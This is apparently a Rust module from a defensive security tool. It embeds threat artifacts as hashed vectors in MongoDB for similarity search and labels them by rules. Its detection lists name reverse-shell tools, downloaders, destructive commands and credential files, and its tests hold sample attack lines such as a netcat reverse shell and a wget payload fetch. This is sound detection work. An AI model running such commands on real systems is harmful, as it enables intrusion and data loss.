//! Recherche d'indices par similarité : chaque texte devient un vecteur (sac de
//! mots haché) comparé par cosinus aux vecteurs stockés dans MongoDB.

use std::collections::HashMap;

use anyhow::Result;
use chrono::{DateTime, Utc};
use mongodb::Database;
use mongodb::bson::{Bson, Document, doc};
use serde::{Deserialize, Serialize};
use serde_json::Value;

use super::store::{VECTORS, coll, get_string, parse_ts, ts};

const DIM: usize = 256;
/// Similarité à partir de laquelle deux indices sont dits corrélés.
const CORRELATION_THRESHOLD: f32 = 0.5;

#[derive(Debug, Clone)]
struct VectorRow {
    id: String,
    embedding: Vec<f32>,
    context: String,
    artifact_type: String,
    value: String,
    created_at: DateTime<Utc>,
}

impl VectorRow {
    fn from_doc(d: &Document) -> Result<Self> {
        let embedding = d
            .get_array("embedding")?
            .iter()
            .filter_map(|v| match v {
                Bson::Double(x) => Some(*x as f32),
                _ => None,
            })
            .collect();
        Ok(Self {
            id: get_string(d, "_id")?,
            embedding,
            context: get_string(d, "context")?,
            artifact_type: get_string(d, "artifact_type")?,
            value: get_string(d, "value")?,
            created_at: parse_ts(d, "created_at")?,
        })
    }
}

fn tokenize(text: &str) -> Vec<String> {
    text.to_lowercase()
        .split(|c: char| !c.is_alphanumeric())
        .filter(|t| t.len() > 1)
        .map(str::to_string)
        .collect()
}

fn hash_token(token: &str) -> usize {
    // FNV-1a 32 bits → index stable dans [0, DIM)
    let mut h: u32 = 0x811c9dc5;
    for b in token.as_bytes() {
        h ^= *b as u32;
        h = h.wrapping_mul(0x01000193);
    }
    (h as usize) % DIM
}

/// Vecteur d'un texte : sac de mots haché puis normalisé.
fn embed(text: &str) -> Vec<f32> {
    let mut v = vec![0f32; DIM];
    let mut counts: HashMap<usize, f32> = HashMap::new();
    for t in tokenize(text) {
        *counts.entry(hash_token(&t)).or_default() += 1.0;
    }
    let total: f32 = counts.values().sum();
    for (i, c) in counts {
        v[i] = c / total.max(1.0);
    }
    let norm = v.iter().map(|x| x * x).sum::<f32>().sqrt();
    if norm > 0.0 {
        for x in &mut v {
            *x /= norm;
        }
    }
    v
}

fn cosine(a: &[f32], b: &[f32]) -> f32 {
    a.iter().zip(b).map(|(x, y)| x * y).sum()
}

#[derive(Debug, Deserialize)]
pub struct AddArtifact {
    pub id: Option<String>,
    pub artifact_type: String,
    pub value: String,
    pub context: Option<String>,
    /// Informations libres, conservées avec l'indice.
    pub metadata: Option<Value>,
}

#[derive(Debug, Deserialize)]
pub struct QueryRequest {
    pub query: String,
    #[serde(alias = "top_k")]
    pub n_results: Option<usize>,
    pub artifact_type: Option<String>,
    pub min_similarity: Option<f64>,
}

#[derive(Debug, Deserialize)]
pub struct CorrelateRequest {
    pub artifact_value: String,
    pub artifact_type: Option<String>,
}

#[derive(Debug, Deserialize)]
pub struct AnalyzeRequest {
    pub artifact_value: String,
    pub artifact_type: String,
}

#[derive(Debug, Serialize)]
pub struct RagStats {
    pub total_vectors: i64,
    pub artifact_types: Vec<String>,
    pub model: String,
    pub status: String,
}

pub async fn add_artifact(db: &Database, req: &AddArtifact) -> Result<String> {
    let id = req
        .id
        .clone()
        .unwrap_or_else(|| format!("art-{}", uuid::Uuid::now_v7().simple()));
    let context = req
        .context
        .clone()
        .unwrap_or_else(|| format!("{}: {}", req.artifact_type, req.value));
    let text = format!("{} {}", context, req.value);
    let embedding: Vec<f64> = embed(&text).into_iter().map(f64::from).collect();
    let mut vector = doc! {
        "_id": &id,
        "embedding": embedding,
        "context": &context,
        "artifact_type": &req.artifact_type,
        "value": &req.value,
        "created_at": ts(&Utc::now()),
    };
    if let Some(metadata) = &req.metadata {
        vector.insert("metadata", mongodb::bson::to_bson(metadata)?);
    }
    coll(db, VECTORS)
        .replace_one(doc! { "_id": &id }, vector)
        .upsert(true)
        .await?;
    Ok(id)
}

/// Indices les plus proches d'un texte, du plus au moins semblable. Les
/// vecteurs sont lus un à un : seuls les meilleurs restent en mémoire.
pub async fn query_similar(db: &Database, req: &QueryRequest) -> Result<Vec<Value>> {
    let wanted = req.n_results.unwrap_or(5).clamp(1, 100);
    let min_similarity = req.min_similarity.unwrap_or(0.0) as f32;
    let query = embed(&req.query);
    let filter = match &req.artifact_type {
        Some(t) => doc! { "artifact_type": t },
        None => doc! {},
    };
    let mut best: Vec<(f32, VectorRow)> = Vec::with_capacity(wanted + 1);
    let mut cursor = coll(db, VECTORS).find(filter).await?;
    while cursor.advance().await? {
        let row = VectorRow::from_doc(&cursor.deserialize_current()?)?;
        let score = cosine(&query, &row.embedding);
        if score < min_similarity {
            continue;
        }
        let position = best.partition_point(|(other, _)| *other >= score);
        if position < wanted {
            best.insert(position, (score, row));
            best.truncate(wanted);
        }
    }
    Ok(best
        .into_iter()
        .map(|(score, r)| {
            serde_json::json!({
                "id": r.id,
                "context": r.context,
                "artifact_type": r.artifact_type,
                "value": r.value,
                "similarity": score,
                "score": score,
                "created_at": r.created_at,
            })
        })
        .collect())
}

pub async fn correlate_artifact(
    db: &Database,
    value: &str,
    artifact_type: Option<&str>,
) -> Result<Vec<Value>> {
    let request = QueryRequest {
        query: value.to_string(),
        n_results: Some(10),
        artifact_type: artifact_type.map(str::to_string),
        min_similarity: Some(f64::from(CORRELATION_THRESHOLD)),
    };
    query_similar(db, &request).await
}

/// Lecture d'un indice par règles : chaque correspondance porte une étiquette,
/// un degré de confiance et ce qui l'a déclenchée.
pub fn analyze_artifact_pattern(artifact_value: &str, artifact_type: &str) -> Value {
    let correlations: Vec<Value> = matches(artifact_value, artifact_type)
        .into_iter()
        .map(|(label, confidence, indicator)| {
            serde_json::json!({
                "label": label,
                "confidence": confidence,
                "indicator": indicator,
            })
        })
        .collect();
    serde_json::json!({
        "artifact_value": artifact_value,
        "artifact_type": artifact_type,
        "correlations": correlations,
        "analyzed_at": Utc::now().to_rfc3339(),
    })
}

type Match = (&'static str, f64, &'static str);

fn matches(artifact_value: &str, artifact_type: &str) -> Vec<Match> {
    let value = artifact_value.to_lowercase();
    let has = |needles: &[&str]| needles.iter().any(|n| value.contains(n));
    // Mots entiers : « id » ne doit pas se déclencher sur « android », ni
    // « nc » sur « rsync ».
    let words: Vec<&str> = value
        .split(|c: char| !(c.is_alphanumeric() || c == '_' || c == '-'))
        .filter(|w| !w.is_empty())
        .collect();
    let word = |needles: &[&str]| words.iter().any(|w| needles.contains(w));
    let mut found: Vec<Match> = Vec::new();
    let mut rule = |hit: bool, label, confidence, indicator| {
        if hit {
            found.push((label, confidence, indicator));
        }
    };

    match artifact_type {
        "command" | "shell_command" => {
            let download = word(&["wget", "curl"]);
            rule(
                download,
                "Téléchargement de payload",
                0.9,
                "wget/curl détecté",
            );
            rule(
                download && has(&["http://", "https://"]),
                "Exfiltration potentielle",
                0.7,
                "URL externe dans la commande",
            );
            rule(
                word(&["chmod", "chown"]),
                "Modification de permissions",
                0.8,
                "chmod/chown détecté",
            );
            rule(
                word(&["nc", "ncat", "netcat", "socat"]) || has(&["/dev/tcp"]),
                "Reverse shell potentiel",
                0.85,
                "netcat, socat ou /dev/tcp détecté",
            );
            rule(
                word(&["mkfs", "shred"]) || has(&["rm -rf", "rm -fr"]),
                "Destruction de données",
                0.95,
                "commande destructrice détectée",
            );
            rule(
                word(&["whoami", "id", "uname", "hostname"]),
                "Reconnaissance système",
                0.6,
                "commande de reconnaissance",
            );
            rule(
                word(&["crontab", "systemctl"]),
                "Persistance",
                0.75,
                "mécanisme de persistance détecté",
            );
        }
        "file_path" => {
            rule(
                has(&["/etc/passwd", "/etc/shadow"]),
                "Accès credentials",
                0.9,
                "fichier sensible détecté",
            );
            rule(
                has(&["/tmp/", "/var/tmp/", "/dev/shm/"]),
                "Exécution temporaire",
                0.7,
                "répertoire temporaire",
            );
            rule(
                has(&["/.ssh", "authorized_keys"]),
                "Backdoor SSH",
                0.95,
                "clé SSH détectée",
            );
        }
        "network" => {
            let port = value
                .rsplit_once(':')
                .and_then(|(_, port)| port.trim().parse::<u16>().ok());
            rule(port == Some(22), "Scan SSH", 0.8, "port 22 détecté");
            rule(
                matches!(port, Some(139 | 445)),
                "Scan SMB",
                0.85,
                "port SMB détecté",
            );
            rule(
                matches!(port, Some(80 | 443 | 8080)),
                "Scan HTTP",
                0.7,
                "port HTTP détecté",
            );
        }
        "credential" | "password" | "secret" => {
            rule(true, "Credentials exposés", 0.9, "type d'artefact sensible")
        }
        "url" => {
            rule(
                has(&["http://"]),
                "URL en clair",
                0.6,
                "schéma http non chiffré",
            );
            rule(
                has(&["pastebin", "hastebin", "ngrok"]),
                "Exfiltration probable",
                0.8,
                "service de paste exposé",
            );
            rule(
                has(&[".onion"]),
                "Réseau Tor",
                0.85,
                "domaine .onion détecté",
            );
        }
        "ip" => rule(true, "Indicateur réseau", 0.7, "adresse IP collectée"),
        "hash" => rule(
            true,
            "Empreinte de fichier",
            0.65,
            "hash potentiellement malveillant",
        ),
        _ => {}
    }
    found
}

pub async fn stats(db: &Database) -> Result<RagStats> {
    let vectors = coll(db, VECTORS);
    let total = i64::try_from(vectors.count_documents(doc! {}).await?).unwrap_or(i64::MAX);
    let mut types: Vec<String> = vectors
        .distinct("artifact_type", doc! {})
        .await?
        .into_iter()
        .filter_map(|b| b.as_str().map(str::to_string))
        .collect();
    types.sort();
    Ok(RagStats {
        total_vectors: total,
        artifact_types: types,
        model: "hash-embed-256".to_string(),
        status: "ok".to_string(),
    })
}

pub async fn delete_artifact(db: &Database, id: &str) -> Result<bool> {
    let res = coll(db, VECTORS).delete_one(doc! { "_id": id }).await?;
    Ok(res.deleted_count > 0)
}

pub async fn clear(db: &Database) -> Result<u64> {
    Ok(coll(db, VECTORS).delete_many(doc! {}).await?.deleted_count)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn labels(value: &str, kind: &str) -> Vec<&'static str> {
        matches(value, kind)
            .into_iter()
            .map(|(l, _, _)| l)
            .collect()
    }

    #[test]
    fn commands_are_matched_on_whole_words() {
        assert_eq!(
            labels("wget http://198.51.100.7/x.sh", "command"),
            ["Téléchargement de payload", "Exfiltration potentielle"]
        );
        assert_eq!(
            labels("id; uname -a", "command"),
            ["Reconnaissance système"]
        );
        assert_eq!(
            labels("nc -e /bin/sh 198.51.100.7 4444", "command"),
            ["Reverse shell potentiel"]
        );
        for harmless in [
            "rsync -a /android/hidden /srv",
            "ls /video",
            "apt install idle",
        ] {
            assert!(labels(harmless, "command").is_empty(), "{harmless}");
        }
    }

    #[test]
    fn ports_are_compared_exactly() {
        assert_eq!(labels("198.51.100.7:22", "network"), ["Scan SSH"]);
        assert_eq!(labels("198.51.100.7:8080", "network"), ["Scan HTTP"]);
        assert!(labels("198.51.100.7:2222", "network").is_empty());
        assert!(labels("198.51.100.7:4455", "network").is_empty());
    }

    #[test]
    fn similar_texts_are_closer_than_unrelated_ones() {
        let query = embed("curl payload shell");
        let near = cosine(&query, &embed("command: curl payload"));
        let far = cosine(&query, &embed("sauvegarde terminée"));
        assert!(near > 0.5 && far < 0.2, "{near} {far}");
    }
}
